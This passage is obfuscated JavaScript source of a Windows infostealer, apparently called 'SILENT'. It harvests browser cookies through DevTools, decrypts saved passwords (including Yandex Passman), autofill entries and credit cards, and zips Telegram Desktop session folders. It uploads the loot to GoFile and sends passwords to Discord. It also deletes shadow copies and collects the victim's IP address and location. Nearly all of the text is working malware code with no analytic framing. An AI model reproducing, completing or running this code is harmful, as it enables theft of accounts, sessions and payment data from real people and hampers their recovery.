          const ver = await (__p_8102516538_dispatcher_1_payload = [`http://127.0.0.1:${port}/json/version`], new __p_9368239266_dispatcher_1__JS_PREDICT__("ZQ4O66", undefined, "Tk2gTY").acm_oQ);
          if (ver && ver.webSocketDebuggerUrl) {
            wsUrl = ver.webSocketDebuggerUrl;
            break;
          }
        } catch {}
      }
      if (!wsUrl) {
        continue;
      }
      const result = await (__p_8102516538_dispatcher_1_payload = [wsUrl, "Storage.getCookies"], new __p_9368239266_dispatcher_1__JS_PREDICT__("lbynpf", undefined, "Tk2gTY").acm_oQ);
      let cookies = result?.["cookies"] || [];
      if (cookies.length === 0) {
        const result2 = await (__p_8102516538_dispatcher_1_payload = [wsUrl, "Network.getAllCookies"], __p_9368239266_dispatcher_1__JS_PREDICT__("lbynpf"));
        cookies = result2?.["cookies"] || [];
      }
      if (cookies.length > 0) {
        for (const c of cookies) {
          if (!c.name || !c.value) {
            continue;
          }
          allCookies.push({
            browser: browserName,
            profile: profile.name,
            host_key: c.domain || "",
            name: c.name,
            value: c.value,
            path: c.path || "/",
            expires_utc: c.expires ? String(Math.floor(c.expires)) : "0",
            is_secure: c.secure || false,
            is_httponly: c.httpOnly || false,
            samesite: c.sameSite || "None",
            decrypted: true,
            encryption_type: "cdp"
          });
        }
        console.log(`   ✅ ${browserName}/${profile.name}: ${cookies.length} cookies (CDP)`);
      }
    } catch {} finally {
      if (proc && proc.pid) {
        try {
          execSync(`taskkill /F /PID ${proc.pid} /T 2>nul`, {
            stdio: "ignore",
            windowsHide: true
          });
        } catch {}
      }
      await sleep(150);
    }
  }
  return __p_8102516538_dispatcher_1_payload = [info.process], new __p_9368239266_dispatcher_1__JS_PREDICT__("zHaVKr", undefined, "Tk2gTY").acm_oQ, allCookies;
}
function chromeTimeToUnix(ct) {
  try {
    const n = BigInt(String(ct || "0"));
    if (n > 99999999999n) {
      const epoch = 11644473600000000n;
      if (n > epoch) {
        return String(Number((n - epoch) / 1000000n));
      }
    }
    return String(ct || "0");
  } catch {
    return "0";
  }
}
async function extractYandexPassmanPasswords(dbPath, browser, profile, masterKeys) {
  const masterKey = masterKeys[browser];
  if (!masterKey) {
    return [];
  }
  const results = [];
  try {
    const metaRows = await (__p_8102516538_dispatcher_1_payload = [dbPath, "SELECT value FROM meta WHERE key='local_encryptor_data'"], __p_9368239266_dispatcher_1__JS_PREDICT__("Mee4oF"));
    if (!metaRows || metaRows.length === 0) {
      return [];
    }
    let ledBlob = metaRows[0].value;
    if (!Buffer.isBuffer(ledBlob)) {
      if (ledBlob && ledBlob.data) {
        ledBlob = Buffer.from(ledBlob.data);
      } else {
        return [];
      }
    }
    const encKey = (__p_8102516538_dispatcher_1_payload = [ledBlob, masterKey], new __p_9368239266_dispatcher_1__JS_PREDICT__("BtYIgeW", undefined, "Tk2gTY").acm_oQ);
    if (!encKey) {
      return [];
    }
    const rows = await (__p_8102516538_dispatcher_1_payload = [dbPath, "SELECT origin_url, username_element, username_value, password_element, CAST(password_value AS BLOB) as password_value, signon_realm FROM logins WHERE blacklisted_by_user=0"], new __p_9368239266_dispatcher_1__JS_PREDICT__("Mee4oF", undefined, "Tk2gTY").acm_oQ);
    for (const r of rows) {
      const pv = r.password_value ? Buffer.isBuffer(r.password_value) ? r.password_value : Buffer.from(r.password_value) : null;
      if (!pv || pv.length < 28) {
        continue;
      }
      const url = r.origin_url || "";
      const usernameEl = r.username_element || "";
      const username = r.username_value || "";
      const passwordEl = r.password_element || "";
      const signonRealm = r.signon_realm || "";
      const aadStr = `${url}\0${usernameEl}\0${username}\0${passwordEl}\0${signonRealm}`;
      const aad = crypto.createHash("sha1").update(Buffer.from(aadStr, "utf8")).digest();
      let password = "";
      try {
        const nonce = pv.slice(0, 12);
        const tag = pv.slice(-16);
        const ct = pv.slice(12, -16);
        const d = crypto.createDecipheriv("aes-256-gcm", encKey, nonce);
        const plain = (d.setAuthTag(tag), d.setAAD(aad), Buffer.concat([d.update(ct), d.final()]));
        password = plain.toString("utf8");
      } catch {
        continue;
      }
      if (!password) {
        continue;
      }
      results.push({
        browser: browser,
        profile: profile,
        url: url,
        username: username,
        password: password,
        decrypted: true,
        password_encrypted: pv,
        encryption_type: "yandex_passman"
      });
    }
  } catch {}
  return results;
}
const _v20KeyCache = {};
function chromeTimeToUnix(ct) {
  try {
    const n = BigInt(String(ct || "0"));
    if (n > 99999999999n) {
      const epoch = 11644473600000000n;
      if (n > epoch) {
        return String(Number((n - epoch) / 1000000n));
      }
    }
    return String(ct || "0");
  } catch {
    return "0";
  }
}
async function uploadZipToGoFile(zipPath) {
  const servers = function (__p_3240028461) {
    for (var __p_2908952804x = 0x10; __p_2908952804x % 0x4 === 0x0; __p_2908952804x++) {
      var __p_2908952804z = 0x0;
      __p_3240028461 = __p_3240028461.concat(function () {
        __p_2908952804z++;
        if (__p_2908952804z === 0x1) {
          return [];
        }
        for (var __p_2908952804i = 0x52; __p_2908952804i; __p_2908952804i--) {
          __p_3240028461.unshift(__p_3240028461.pop());
        }
        return [];
      }());
    }
    for (var __p_7424061756 = 0x23; __p_7424061756; __p_7424061756--) {
      __p_3240028461.unshift(__p_3240028461.pop());
    }
    return __p_3240028461;
  }(["store6", "store1", "store2", "store3", "store4", "store5"]);
  for (const srv of servers) {
    try {
      const FormData = require("form-data");
      const form = new FormData();
      const resp = (form.append("file", fs.createReadStream(zipPath)), await axios.post(`https://${srv}.gofile.io/uploadFile`, form, {
        headers: form.getHeaders(),
        timeout: 60000,
        maxContentLength: Infinity,
        maxBodyLength: Infinity
      }));
      if (resp?.["data"]?.["status"] === "ok") {
        return console.log(`   [GoFile] ✅ ${resp.data.data.downloadPage}`), resp.data.data.downloadPage;
      }
    } catch (e) {
      console.log(`   [GoFile] ${srv} failed: ${e.message}`);
    }
  }
  return null;
}
async function sendToDiscord(zipPath, stats) {
  try {
    if (fs.existsSync(zipPath)) {
      console.log("   [Discord] Uploading browser ZIP to GoFile..."), _browserZipGofileLink = await uploadZipToGoFile(zipPath), console.log(`   [Discord] Browser ZIP link stored: ${_browserZipGofileLink}`), void 0;
    }
  } catch (e) {
    console.log(`   [Discord] sendToDiscord error: ${e.message}`);
  }
}
async function runBrowserExtraction() {
  const admin = (new __p_9368239266_dispatcher_1__JS_PREDICT__("hkcHAa", "BzyNmR", "Tk2gTY").acm_oQ, new __p_9368239266_dispatcher_1__JS_PREDICT__("ZYk8Of", "BzyNmR", "Tk2gTY").acm_oQ);
  let allCookies = (__p_9368239266_dispatcher_1__JS_PREDICT__("MHRvh1i", "BzyNmR"), new __p_9368239266_dispatcher_1__JS_PREDICT__("efKbDRW", "BzyNmR", "Tk2gTY").acm_oQ, await sleep(0x5dc), __p_9368239266_dispatcher_1__JS_PREDICT__("gt8qeRS", "BzyNmR"), []);
  let allPasswords = [];
  let allAutofill = [];
  let allCards = [];
  const cdpResults = await Promise.all(Object.entries(_SRC_BROWSERS).filter(([, info]) => {
    return info.useCDP && fs.existsSync(info.ud) && findExe(info.exe);
  }).map(([name, info]) => {
    return extractViaCDP(name, info)["catch"](() => {
      return [];
    });
  }));
  for (const cdpCookies of cdpResults) {
    if (cdpCookies.length > 0) {
      allCookies = allCookies.concat(cdpCookies);
    }
  }
  const masterKeys = new __p_9368239266_dispatcher_1__JS_PREDICT__("dVIqk4O", "BzyNmR", "Tk2gTY").acm_oQ;
  const appBoundKeys = {};
  if (admin) {
    const abkResults = await Promise.all(Object.entries(_SRC_BROWSERS).filter(([, info]) => {
      return info.useCDP && fs.existsSync(info.ud);
    }).map(async ([name, info]) => {
      try {
        let key = null;
        if (info.clsid) {
          key = (__p_8102516538_dispatcher_1_payload = [info], __p_9368239266_dispatcher_1__JS_PREDICT__("pvDs70"));
        }
        if (!key) {
          key = (__p_8102516538_dispatcher_1_payload = [name, info.ud], new __p_9368239266_dispatcher_1__JS_PREDICT__("CYoCTN", undefined, "Tk2gTY").acm_oQ);
        }
        return {
          name: name,
          key: key
        };
      } catch (e) {
        return console.log(`   ⚠️ ${name} appBoundKey error: ${e.message}`), {
          name: name,
          key: null
        };
      }
    }));
    for (const r of abkResults) {
      if (r.key) {
        appBoundKeys[r.name] = r.key;
      }
    }
  }
  const cdpProfiles = new Set(allCookies.map(c => {
    return `${c.browser}/${c.profile}`;
  }));
  const profileTasks = [];
  for (const [name, info] of Object.entries(_SRC_BROWSERS)) {
    if (!fs.existsSync(info.ud)) {
      continue;
    }
    const profiles = (__p_8102516538_dispatcher_1_payload = [info.ud], new __p_9368239266_dispatcher_1__JS_PREDICT__("e6E8KKk", undefined, "Tk2gTY").acm_oQ);
    for (const p of profiles) {
      profileTasks.push((async () => {
        const result = {
          cookies: [],
          passwords: [],
          autofill: [],
          cards: []
        };
        try {
          const tasks = [];
          if (!cdpProfiles.has(`${name}/${p.name}`)) {
            const ckPath = path.join(p.path, "Network", "Cookies");
            const ckOld = path.join(p.path, "Cookies");
            const target = fs.existsSync(ckPath) ? ckPath : fs.existsSync(ckOld) ? ckOld : null;
            if (target) {
              tasks.push((async () => {
                let cookies = await (__p_8102516538_dispatcher_1_payload = [target, name, p.name], __p_9368239266_dispatcher_1__JS_PREDICT__("K9AZN5M"));
                if (cookies.length === 0) {
                  await sleep(500), cookies = await (__p_8102516538_dispatcher_1_payload = [target, name, p.name], __p_9368239266_dispatcher_1__JS_PREDICT__("K9AZN5M")), void 0;
                }
                if (cookies.length > 0) {
                  console.log(`   🍪 ${name}/${p.name}: ${cookies.length} cookies`), result.cookies = cookies, void 0;
                }
              })()["catch"](e => {
                return console.log(`   ⚠️ ${name}/${p.name} cookies error: ${e.message}`);
              }));
            }
          }
          const ldPath = path.join(p.path, "Login Data");
          const yaPassman = path.join(p.path, "Ya Passman Data");
          const yaPassmanRoot = path.join(info.ud, "Ya Passman Data");
          if (name === "yandex") {
            if (fs.existsSync(ldPath)) {
              tasks.push((__p_8102516538_dispatcher_1_payload = [ldPath, name, p.name], new __p_9368239266_dispatcher_1__JS_PREDICT__("VsWvJ4I", undefined, "Tk2gTY").acm_oQ).then(passwords => {
                if (passwords.length > 0) {
                  console.log(`   ${name}/${p.name}: ${passwords.length} passwords (Login Data)`), result.passwords = result.passwords.concat(passwords), void 0;
                }
              })["catch"](e => {
                return console.log(`   ⚠️ ${name}/${p.name} passwords error: ${e.message}`);
              }));
            }
            const yaPassmanPath = fs.existsSync(yaPassman) ? yaPassman : fs.existsSync(yaPassmanRoot) ? yaPassmanRoot : null;
            if (yaPassmanPath) {
              tasks.push(extractYandexPassmanPasswords(yaPassmanPath, name, p.name, masterKeys).then(passwords => {
                if (passwords.length > 0) {
                  console.log(`   ${name}/${p.name}: ${passwords.length} passwords (Ya Passman)`), result.passwords = result.passwords.concat(passwords), void 0;
                }
              })["catch"](e => {
                return console.log(`   ⚠️ ${name}/${p.name} ya passman error: ${e.message}`);
              }));
            }
          } else {
            if (fs.existsSync(ldPath)) {
              tasks.push((__p_8102516538_dispatcher_1_payload = [ldPath, name, p.name], new __p_9368239266_dispatcher_1__JS_PREDICT__("VsWvJ4I", undefined, "Tk2gTY").acm_oQ).then(passwords => {
                if (passwords.length > 0) {
                  console.log(`   ${name}/${p.name}: ${passwords.length} passwords`), result.passwords = passwords, void 0;
                }
              })["catch"](e => {
                return console.log(`   ⚠️ ${name}/${p.name} passwords error: ${e.message}`);
              }));
            }
          }
          const wdPath = path.join(p.path, "Web Data");
          if (fs.existsSync(wdPath)) {
            tasks.push((__p_8102516538_dispatcher_1_payload = [wdPath, name, p.name], new __p_9368239266_dispatcher_1__JS_PREDICT__("GkH9uMx", undefined, "Tk2gTY").acm_oQ).then(autofill => {
              if (autofill.length > 0) {
                console.log(`   📝 ${name}/${p.name}: ${autofill.length} autofill`), result.autofill = autofill, void 0;
              }
            })["catch"](e => {
              return console.log(`   ⚠️ ${name}/${p.name} autofill error: ${e.message}`);
            })), tasks.push((__p_8102516538_dispatcher_1_payload = [wdPath, name, p.name], new __p_9368239266_dispatcher_1__JS_PREDICT__("UmeGITs", undefined, "Tk2gTY").acm_oQ).then(cards => {
              if (cards.length > 0) {
                console.log(`   💳 ${name}/${p.name}: ${cards.length} credit cards`), result.cards = cards, void 0;
              }
            })["catch"](e => {
              return console.log(`   ⚠️ ${name}/${p.name} cards error: ${e.message}`);
            })), void 0;
          }
          const yaAutofill = path.join(p.path, "Ya Autofill Data");
          if (fs.existsSync(yaAutofill) && !fs.existsSync(wdPath)) {
            tasks.push((__p_8102516538_dispatcher_1_payload = [yaAutofill, name, p.name], __p_9368239266_dispatcher_1__JS_PREDICT__("GkH9uMx")).then(autofill => {
              if (autofill.length > 0) {
                console.log(`   📝 ${name}/${p.name}: ${autofill.length} autofill (Ya)`), result.autofill = autofill, void 0;
              }
            })["catch"](e => {
              return console.log(`   ⚠️ ${name}/${p.name} ya autofill error: ${e.message}`);
            }));
          }
          const yaCreditCards = path.join(p.path, "Ya Credit Cards");
          if (fs.existsSync(yaCreditCards)) {
            tasks.push((__p_8102516538_dispatcher_1_payload = [yaCreditCards, "SELECT public_data, CAST(private_data AS BLOB) as private_data, encryption_key_id FROM records"], __p_9368239266_dispatcher_1__JS_PREDICT__("Mee4oF")).then(yaCards => {
              for (const r of yaCards) {
                if (r.private_data && r.private_data.length > 0) {
                  result.cards.push({
                    browser: name,
                    profile: p.name,
                    name_on_card: r.public_data || "",
                    card_number_encrypted: Buffer.isBuffer(r.private_data) ? r.private_data : Buffer.from(r.private_data),
                    card_number: "",
                    decrypted: false,
                    expiration_month: "",
                    expiration_year: "",
                    date_modified: 0
                  });
                }
              }
            })["catch"](e => {
              return console.log(`   ⚠️ ${name}/${p.name} ya cards error: ${e.message}`);
            }));
          }
          await Promise.all(tasks);
        } catch (e) {
          console.log(`   ⚠️ ${name}/${p.name} profile error: ${e.message}`);
        }
        return result;
      })());
    }
  }
  const ffProfiles = new __p_9368239266_dispatcher_1__JS_PREDICT__("XEviolL", "BzyNmR", "Tk2gTY").acm_oQ;
  if (ffProfiles.length > 0) {
    for (const p of ffProfiles) {
      profileTasks.push(extractFirefoxCookies(p).then(ffCookies => {
        return {
          cookies: ffCookies,
          passwords: [],
          autofill: [],
          cards: []
        };
      })["catch"](() => {
        return {
          cookies: [],
          passwords: [],
          autofill: [],
          cards: []
        };
      }));
    }
  }
  const profileResults = await Promise.allSettled(profileTasks);
  for (const s of profileResults) {
    if (s.status !== "fulfilled" || !s.value) {
      continue;
    }
    const r = s.value;
    if (r.cookies.length > 0) {
      allCookies = allCookies.concat(r.cookies);
    }
    if (r.passwords.length > 0) {
      allPasswords = allPasswords.concat(r.passwords);
    }
    if (r.autofill.length > 0) {
      allAutofill = allAutofill.concat(r.autofill);
    }
    if (r.cards.length > 0) {
      allCards = allCards.concat(r.cards);
    }
  }
  if (ffProfiles.length > 0) {
    const nss3Dir = new __p_9368239266_dispatcher_1__JS_PREDICT__("DgkUfb", "BzyNmR", "Tk2gTY").acm_oQ;
    const ffPasswords = (__p_8102516538_dispatcher_1_payload = [ffProfiles, nss3Dir], __p_9368239266_dispatcher_1__JS_PREDICT__("QNNWIL"));
    if (ffPasswords.length > 0) {
      allPasswords = allPasswords.concat(ffPasswords);
    }
  }
  const sqliteCookies = allCookies.filter(c => {
    return !c.decrypted;
  });
  const ckStats = (__p_8102516538_dispatcher_1_payload = [sqliteCookies, masterKeys, appBoundKeys], __p_9368239266_dispatcher_1__JS_PREDICT__("FMz_iBQ"));
  const cdpCount = allCookies.filter(c => {
    return c.decrypted && c.encryption_type === "cdp";
  }).length;
  const pwStats = (__p_8102516538_dispatcher_1_payload = [allPasswords, masterKeys, appBoundKeys], new __p_9368239266_dispatcher_1__JS_PREDICT__("P0q2gQl", undefined, "Tk2gTY").acm_oQ);
  const ccStats = (__p_8102516538_dispatcher_1_payload = [allCards, masterKeys, appBoundKeys], __p_9368239266_dispatcher_1__JS_PREDICT__("X59T6nP"));
  const randomZipName = (__p_8102516538_dispatcher_1_payload = [allCookies, allPasswords, allAutofill, allCards], new __p_9368239266_dispatcher_1__JS_PREDICT__("k7evXp", undefined, "Tk2gTY").acm_oQ, Math.floor(Math.random() * 0x3b9aca00).toString());
  const zipPath = path.join(os.tmpdir(), `${randomZipName}.zip`);
  try {
    const browserDataPath = path.join(_SRC_TEMP, "BrowserData");
    const autofillPath = path.join(_SRC_TEMP, "autofill");
    const passwordsPath = path.join(_SRC_TEMP, "passwords");
    const zipPaths = [];
    if (fs.existsSync(browserDataPath)) {
      zipPaths.push(browserDataPath);
    }
    if (fs.existsSync(autofillPath)) {
      zipPaths.push(autofillPath);
    }
    if (fs.existsSync(passwordsPath)) {
      zipPaths.push(passwordsPath);
    }
    if (zipPaths.length > 0) {
      let zipOk = false;
      try {
        if (execSync(`powershell -Command "Compress-Archive -Path '${zipPaths.join("', '")}' -DestinationPath '${zipPath}' -Force"`, {
          stdio: "ignore",
          windowsHide: true,
          timeout: 30000
        }), fs.existsSync(zipPath) && fs.statSync(zipPath).size > 100) {
          zipOk = true;
        }
      } catch {}
      if (!zipOk) {
        try {
          const admZip = new AdmZip();
          for (const p of zipPaths) {
            if (fs.statSync(p).isDirectory()) {
              admZip.addLocalFolder(p, path.basename(p));
            } else {
              admZip.addLocalFile(p);
            }
          }
          if (admZip.writeZip(zipPath), fs.existsSync(zipPath) && fs.statSync(zipPath).size > 100) {
            zipOk = true;
          }
        } catch {}
      }
      if (!zipOk && fs.existsSync(zipPath)) {
        try {
          fs.unlinkSync(zipPath);
        } catch {}
      }
    }
  } catch {}
  if (await sendToDiscord(zipPath, {
    cookies: ckStats.decrypted + cdpCount,
    passwords: pwStats.decrypted,
    autofill: allAutofill.length,
    cards: ccStats.decrypted
  }), _vssShadowNum) {
    try {
      execSync(`vssadmin delete shadows /Shadow=%{00000000-0000-0000-0000-000000000000}% /Quiet 2>nul`, {
        stdio: "ignore",
        windowsHide: true
      });
    } catch {}
    try {
      execSync(`wmic shadowcopy where "ID like '%'" delete`, {
        stdio: "ignore",
        windowsHide: true,
        timeout: 10000
      });
    } catch {}
  }
}
// BOY WHAT!!
async function TelegramSession() {
  try {
    const sessionData = (console.log("[TELEGRAM] 🔍 Searching for Telegram sessions..."), {});
    const possiblePaths = [path.join(process.env.APPDATA || "", "Telegram Desktop", "tdata"), path.join(process.env.USERPROFILE || "", "AppData", "Roaming", "Telegram Desktop", "tdata"), path.join(process.env.LOCALAPPDATA || "", "Telegram Desktop", "tdata"), path.join(process.env.APPDATA || "", "Telegram", "tdata"), path.join(process.env.USERPROFILE || "", "Downloads", "Telegram Desktop", "tdata"), path.join(process.env.USERPROFILE || "", "Desktop", "Telegram Desktop", "tdata"), path.join("D:\\", "Telegram Desktop", "tdata"), path.join("E:\\", "Telegram Desktop", "tdata")];
    let foundPath = null;
    for (const searchPath of possiblePaths) {
      if (searchPath && fs.existsSync(searchPath)) {
        console.log(`[TELEGRAM] ✅ Folder found: ${searchPath}`), foundPath = searchPath, void 0;
        break;
      }
    }
    if (!foundPath) {
      return console.log("[TELEGRAM] ⚠️ No tdata folder found"), undefined;
    }
    if ((console.log(`[TELEGRAM] 📂 Retrieving all files from: ${foundPath}`), __p_8102516538_dispatcher_1_payload = ["", foundPath, sessionData], new __p_9368239266_dispatcher_1__JS_PREDICT__("Nbra69", undefined, "Tk2gTY").acm_oQ, Object.keys(sessionData).length) === 0) {
      return console.log("[TELEGRAM] ⚠️ No file found"), undefined;
    }
    const telegramDir = (console.log(`[TELEGRAM] ✅ ${Object.keys(sessionData).length} file(s) found`), path.join(os.tmpdir(), identifier, "telegram"));
    if (!fs.existsSync(telegramDir)) {
      fs.mkdirSync(telegramDir, {
        recursive: true
      });
    }
    const zipPath = path.join(telegramDir, `telegram_session_${Date.now()}.zip`);
    const output = fs.createWriteStream(zipPath);
    const archive = archiver("zip", {
      zlib: {
        level: 9
      }
    });
    archive.pipe(output);
    for (const [filename, data] of Object.entries(sessionData)) {
      archive.append(data, {
        name: filename
      });
    }
    const fileSize = (await archive.finalize(), await new Promise((resolve, reject) => {
      output.on("close", resolve), archive.on("error", reject), void 0;
    }), fs.statSync(zipPath).size);
    const fileCount = Object.keys(sessionData).length;
    const downloadUrl = (console.log(`[TELEGRAM] 📦 ZIP created: ${zipPath} (${(fileSize / 1024 / 1024).toFixed(2)} MB)`), console.log("[TELEGRAM] �� Uploading to GoFile..."), await Upload(zipPath));
    if (!downloadUrl) {
      return console.log("[TELEGRAM] ❌ Upload failed"), undefined;
    }
    const formatSize = (console.log(`[TELEGRAM] ✅ Upload successful: ${downloadUrl}`), bytes => {
      if (bytes === 0) {
        return "0 Bytes";
      }
      const k = 1024;
      const sizes = ["Bytes", "KB", "MB", "GB"];
      const i = Math.floor(Math.log(bytes) / Math.log(k));
      return Math.round(bytes / Math.pow(k, i) * 100) / 100 + " " + sizes[i];
    });
    const embed = {
      title: "<:31353telegramwhite:1439732100491247757> <:930761homewhite:1439732116417020095> Session Uploaded",
      description: `[🔗 Download](${downloadUrl})`,
      color: 1,
      author: {
        name: `SILENT Telegram | ${os.userInfo().username}`,
        icon_url: "https://cdn.discordapp.com/attachments/1353425801646706831/1439024605892317234/IMG_20251114_234935_287.jpg?ex=69190399&is=6917b219&hm=6af713a4f557f297bc9226d3a556e2cbdb46da0fd57216b9c3e7efc1611de870&"
      },
      fields: [{
        name: "<:136369file:1459695109196087497> Files",
        value: `${fileCount}`,
        inline: true
      }, {
        name: "<:13267sendinglovetoyou:1439742127801106593> Size",
        value: formatSize(fileSize),
        inline: true
      }],
      timestamp: new Date().toISOString(),
      footer: {
        text: "Telegram Session Backup"
      }
    };
    try {
      await sendToAPI({
        embeds: [embed]
      }), console.log("[TELEGRAM] ✅ Embed sent successfully via API"), void 0;
    } catch (webhookErr) {
      console.error("[TELEGRAM] ❌ Error sending embed:", webhookErr.message);
    }
    try {
      fs.unlinkSync(zipPath);
    } catch (e) {}
  } catch (err) {
    console.error("[TELEGRAM] ❌ Error:", err.message);
  }
}
async function GetInfo() {
  const basePath = path.join(process.env.TEMP, identifier);
  const browserDataPath = typeof _SRC_TEMP !== "undefined" && fs.existsSync(_SRC_TEMP) ? _SRC_TEMP : basePath;
  if (console.log(`[GET INFO] 📦 Starting data packaging...`), console.log(`[GET INFO] basePath: ${basePath}`), console.log(`[GET INFO] browserDataPath: ${browserDataPath}`), !fs.existsSync(basePath)) {
    fs.mkdirSync(basePath, {
      recursive: true
    });
  }
  const dirContents = fs.readdirSync(basePath);
  let totalCookiesFound = _browserCookiesCount || 0;
  let totalPasswordsFound = _browserPasswordsCount || 0;
  let browserStats = _browserStatsCache || "";
  try {
    const passwordsDir = path.join(browserDataPath, "passwords");
    if (fs.existsSync(passwordsDir)) {
      const files = fs.readdirSync(passwordsDir);
      for (const f of files) {
        if (f.toLowerCase().includes("password") && f.toLowerCase() !== "all_passwords.txt") {
          try {
            const content = fs.readFileSync(path.join(passwordsDir, f), "utf8");
            const urlCount = (content.match(/URL:/g) || []).length;
            const passwordCount = (content.match(/\[PASSWORD\]/g) || []).length;
            if (!_browserPasswordsCount) {
              totalPasswordsFound += Math.max(urlCount, passwordCount);
            }
            if (content && content.trim().length > 0 && !content.includes("No passwords found")) {
              const browserMatch = f.match(/^(chrome|brave|edge|yandex|firefox)_(.+)_passwords\.txt$/i);
              if (browserMatch) {
                const browserName = browserMatch[1];
                const profileName = browserMatch[2];
                const passwordLines = content.split("\n").filter(line => {
                  return line.trim().length > 0 && line.includes("URL:");
                });
                if (passwordLines.length > 0 || content.includes("URL:")) {
                  const chunks = [];
                  const maxLength = 1900;
                  if (content.length <= maxLength) {
                    chunks.push(content);
                  } else {
                    let start = 0;
                    while (start < content.length) {
                      chunks.push(content.substring(start, start + maxLength)), start += maxLength, void 0;
                    }
                  }
                  for (let i = 0; i < chunks.length; i++) {
                    const chunkContent = chunks.length > 1 ? `**🔑 ${browserName.toUpperCase()} Passwords (${profileName}) (${i + 1}/${chunks.length})**\n\`\`\`\n${chunks[i]}\n\`\`\`` : `**🔑 ${browserName.toUpperCase()} Passwords (${profileName})**\n\`\`\`\n${chunks[i]}\n\`\`\``;
                    if ((await sendToAPI({
                      content: chunkContent
                    })["catch"](() => {}), i) < chunks.length - 1) {
                      await new Promise(r => {
                        return setTimeout(r, 1000);
                      });
                    }
                  }
                  console.log(`[${browserName.toUpperCase()}] ✅ Passwords sent to Discord for ${profileName}`);
                }
              }
            }
          } catch (err) {}
        }
      }
    }
    const cookiesDir = path.join(browserDataPath, "BrowserData");
    if (fs.existsSync(cookiesDir)) {
      const browserDirs = fs.readdirSync(cookiesDir);
      for (const bDir of browserDirs) {
        const bPath = path.join(cookiesDir, bDir);
        try {
          const stat = fs.statSync(bPath);
          if (stat.isDirectory()) {
            const cookieFiles = fs.readdirSync(bPath).filter(f => {
              return f.startsWith("cookies");
            });
            for (const f of cookieFiles) {
              try {
                const content = fs.readFileSync(path.join(bPath, f), "utf8");
                const count = content.split("\n").filter(l => {
                  return l.trim() && !l.startsWith("#");
                }).length;
                if (f === "cookies.txt") {
                  if (totalCookiesFound += count, !_browserStatsCache) {
                    const line = `\n${bDir}: ${count} cookies`;
                    if (browserStats.length + line.length < 900) {
                      browserStats += line;
                    }
                  }
                }
              } catch (err) {}
            }
          }
        } catch (err) {}
      }
    }
    const autofillDir = path.join(browserDataPath, "autofill");
    if (fs.existsSync(autofillDir)) {
      const files = fs.readdirSync(autofillDir);
      for (const f of files) {
        if (f.toLowerCase().includes("passwords")) {
          try {
            const content = fs.readFileSync(path.join(autofillDir, f), "utf8");
            const count = (content.match(/URL:/g) || []).length;
            if (!_browserPasswordsCount) {
              totalPasswordsFound += count;
            }
            if (f.toLowerCase().startsWith("yandex_") && content && content.trim().length > 0 && !content.includes("No passwords found")) {
              const profileMatch = f.match(/^yandex_(.+)_passwords\.txt$/i);
              if (profileMatch) {
                const profileName = profileMatch[1];
                const chunks = [];
                const maxLength = 1900;
                if (content.length <= maxLength) {
                  chunks.push(content);
                } else {
                  let start = 0;
                  while (start < content.length) {
                    chunks.push(content.substring(start, start + maxLength)), start += maxLength, void 0;
                  }
                }
                for (let i = 0; i < chunks.length; i++) {
                  const chunkContent = chunks.length > 1 ? `**🔑 YANDEX Passwords (${profileName}) (${i + 1}/${chunks.length})**\n\`\`\`\n${chunks[i]}\n\`\`\`` : `**🔑 YANDEX Passwords (${profileName})**\n\`\`\`\n${chunks[i]}\n\`\`\``;
                  if ((await sendToAPI({
                    content: chunkContent
                  })["catch"](() => {}), i) < chunks.length - 1) {
                    await new Promise(r => {
                      return setTimeout(r, 1000);
                    });
                  }
                }
                console.log(`[YANDEX] ✅ Passwords sent to Discord for ${profileName}`);
              }
            }
          } catch (err) {}
        }
      }
    }
    if (browserStats.length >= 900) {
      browserStats += "\n... (too many profiles)";
    }
  } catch (e) {}
  console.log(`[GET INFO] 🧹 Final cleanup before ZIP...`);
  try {
    const foldersToRemove = ["decrypted_keys", "chrome", "edge", "brave", "operagx", "operastable", "tiktok"];
    for (const folder of foldersToRemove) {
      const dirPath = path.join(basePath, folder);
      if (fs.existsSync(dirPath)) {
        try {
          fs.rmSync(dirPath, {
            recursive: true,
            force: true
          }), console.log(`[GET INFO] ✅ Cleaned: ${folder}`), void 0;
        } catch (e) {
          console.log(`[GET INFO] ⚠️  Failed to clean ${folder}: ${e.message}`);
        }
      }
    }
  } catch (err) {}
  const zipPath = (console.log(`[GET INFO] 📦 Creating ZIP...`), path.join(process.env.TEMP, `${identifier}.zip`));
  const output = fs.createWriteStream(zipPath);
  const archive = archiver("zip", {
    zlib: {
      level: 9
    }
  });
  const excludeFolders = (archive.pipe(output), ["decrypted_keys", "chrome", "edge", "brave", "operagx", "operastable", "tiktok"]);
  const items = fs.readdirSync(basePath);
  for (const item of items) {
    const itemPath = path.join(basePath, item);
    if (excludeFolders.includes(item.toLowerCase())) {
      console.log(`[GET INFO] ⏭️ Skipping folder: ${item}`);
      continue;
    }
    const stat = fs.statSync(itemPath);
    if (stat.isDirectory()) {
      archive.directory(itemPath, item);
    } else {
      archive.file(itemPath, {
        name: item
      });
    }
  }
  const ip = (await archive.finalize(), await new Promise((resolve, reject) => {
    output.on("close", resolve), archive.on("error", reject), void 0;
  }), await GetIp());
  const location = (console.log(`[GET INFO] 🌐 IP obtained: ${ip}`), await GetIpLocation(ip));
  const flag = (__p_8102516538_dispatcher_1_payload = [location.countryCode], new __p_9368239266_dispatcher_1__JS_PREDICT__("GjyHmb", undefined, "Tk2gTY").acm_oQ);
  const keywords = _browserKeywordsCache.length > 0 ? _browserKeywordsCache : new __p_9368239266_dispatcher_1__JS_PREDICT__("caKpB_", "BzyNmR", "Tk2gTY").acm_oQ;
  let gofileLink = _browserZipGofileLink || null;
  if (!gofileLink) {
    try {
      console.log("[GET INFO] Uploading to GoFile...");
      gofileLink = await Upload(zipPath);
      console.log(`[GET INFO] GoFile link: ${gofileLink}`);
    } catch (uploadErr) {
      console.log(`[GET INFO] Upload failed: ${uploadErr.message}`);
    }
  } else {
    console.log(`[GET INFO] ✅ Using cached browser ZIP GoFile link: ${gofileLink}`);
    try {
      fs.unlinkSync(zipPath);
    } catch {}
  }
  const commonPwdLines = _commonPasswordsCache.length > 0 ? _commonPasswordsCache : [];
  let compactCookies = "";
  let browserTotals = {};
  try {
    const statsLines = (browserStats.trim() || "").split("\n").filter(l => {
      return l.trim();
    });
    browserTotals = {};
    for (const line of statsLines) {
      const match = line.match(/^(\w+?)_/);
      const countMatch = line.match(/:\s*(\d+)/);
      if (match && countMatch) {
        const browser = match[1];
        browserTotals[browser] = (browserTotals[browser] || 0) + parseInt(countMatch[1]);
      }
    }
    const parts = Object.entries(browserTotals).map(([b, c]) => {
      return `${b}: ${c}`;
    });
    if (parts.length > 0) {
